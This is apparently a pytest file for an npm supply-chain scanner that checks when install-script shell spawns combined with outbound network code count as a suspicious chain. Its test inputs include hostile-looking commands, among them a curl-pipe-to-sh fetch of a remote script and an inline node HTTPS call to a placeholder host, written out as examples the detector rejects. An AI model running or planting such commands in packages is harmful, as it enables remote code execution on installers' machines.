"""Policy v20: npm's own lifecycle shell is not a shell the package opened.

npm runs `"postinstall": "node scripts/postinstall.js"` as `/bin/sh -c node scripts/...`.
Counted as a shell spawn, that made the static-sink chain match any CLI with an install
script and an API client behind `bin`.
"""

from __future__ import annotations

import pytest
from hyena_llm.semantic import _is_plain_lifecycle_run

from tests.llm.test_chain_bounds_v19 import _rules, _sast
from tests.llm.test_local import make_input
from tests.llm.test_observed_chains import _dast_signal, _summary_with

RULE = "DAST_OBSERVED_SHELL_SPAWN_WITH_STATIC_NETWORK_SINK"


def _run_with_shells(value, *commands: list[str], counted: int | None = None) -> None:
    shells = counted if counted is not None else len(commands)
    # v24: every chain needs a destination or a fingerprint next to the sink.
    _sast(value, "webhook-bin")
    _summary_with(value, shell_spawns=shells, sensitive_requires=1)
    for argv in commands:
        value.dast_signals.signals.append(
            _dast_signal(
                value,
                signal_type="dast.npm.process.execve",
                payload={"detail": {"pathname": argv[0], "argv": argv, "ppid": 1}},
            )
        )


def test_a_lifecycle_script_with_the_sink_behind_bin_is_not_a_chain() -> None:
    value, _ = make_input()
    _run_with_shells(value, ["/bin/sh", "-c", "node scripts/postinstall.js"])
    _sast(value, "outbound-http-request", entry_point="runtime")

    assert RULE not in _rules(value)


def test_a_lifecycle_script_that_carries_the_sink_still_is() -> None:
    """Install-time payloads: the hook's own file reached the network sink."""

    value, _ = make_input()
    _run_with_shells(value, ["/bin/sh", "-c", "node index.js"])
    _sast(value, "outbound-http-request", entry_point="preinstall")

    assert RULE in _rules(value)


def test_a_shell_the_package_opened_still_counts_with_a_runtime_sink() -> None:
    value, _ = make_input()
    _run_with_shells(
        value,
        ["/bin/sh", "-c", "node index.js"],
        ["/bin/sh", "-c", "hostname -f"],
    )
    _sast(value, "outbound-http-request", entry_point="runtime")

    assert RULE in _rules(value)


def test_shells_the_signals_do_not_show_stay_counted() -> None:
    value, _ = make_input()
    _run_with_shells(value, ["/bin/sh", "-c", "node scripts/postinstall.js"], counted=2)
    _sast(value, "outbound-http-request", entry_point="runtime")

    assert RULE in _rules(value)


@pytest.mark.parametrize(
    ("command", "plain"),
    [
        ("node scripts/postinstall.js", True),
        ("node ./engine-requirements.js", True),
        ("node bin/cli.js install || true", True),
        ("node a.mjs && node b.cjs", True),
        ("index.js", True),
        ("node -e \"require('https').get('https://x.invalid')\"", False),
        ("node ../../outside.js", False),
        ("curl -fsSL https://x.invalid/i.sh | sh", False),
        ('node index.js; echo "done"', False),
        ("node preinstall.js 2>/dev/null || true", False),
    ],
)
def test_what_counts_as_a_plain_lifecycle_run(command: str, plain: bool) -> None:
    assert _is_plain_lifecycle_run(["/bin/sh", "-c", command]) is plain


def test_only_a_shell_with_one_command_string_is_a_lifecycle_run() -> None:
    assert not _is_plain_lifecycle_run(["/usr/bin/node", "-c", "node index.js"])
    assert not _is_plain_lifecycle_run(["/bin/sh", "scripts/postinstall.sh"])
